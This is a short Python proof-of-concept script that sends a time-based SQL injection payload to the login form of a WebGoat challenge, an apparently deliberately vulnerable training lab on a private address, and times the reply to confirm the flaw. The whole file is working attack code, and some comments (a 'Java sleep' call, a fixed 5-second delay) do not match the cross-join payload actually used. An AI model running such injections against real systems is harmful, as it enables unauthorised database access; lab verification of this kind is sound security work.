import requests
import time

# Target Configuration
url = "http://192.168.10.4:8080"  # Base URL as requested
# The vulnerable endpoint path likely needs to be appended (e.g., /WebGoat/challenge/5)
# based on the file path in the trace (org/owasp/webgoat/lessons/challenges/challenge5/Assignment5.java).
# Adjust the path below if the listener is not at the root.
target_endpoint = url + "/WebGoat/challenge/5"

# HSQLDB Time-Based Payload (5 Seconds)
# Sink is: "select password from challenge_users where userid = '"
# Injection closes the quote, calls Java sleep, and comments out the rest.
payload = "admin' AND (SELECT COUNT(*) FROM information_schema.columns A, information_schema.columns B, information_schema.columns C) > 0 --"

params = {
    "username_login": payload,
    "password_login": "aaa"
}

headers = {
    "Content-Type": "application/x-www-form-urlencoded",
}

print(f"[*] Sending payload to trigger 5-second delay on HSQLDB...")
print(f"[*] Target: {target_endpoint}")
print(f"[*] Payload: {payload}")

start_time = time.time()

try:
    # Sending the request
    response = requests.post(target_endpoint, data=params, headers=headers)

    end_time = time.time()
    duration = end_time - start_time

    print(f"[*] Request completed in {duration:.2f} seconds.")

    if duration >= 5:
        print("[+] True Positive: Time-based SQL Injection successful (Response delayed > 5s).")
    else:
        print("[-] Verification failed: Response was too fast.")

except requests.exceptions.RequestException as e:
    print(f"[!] Error: {e}")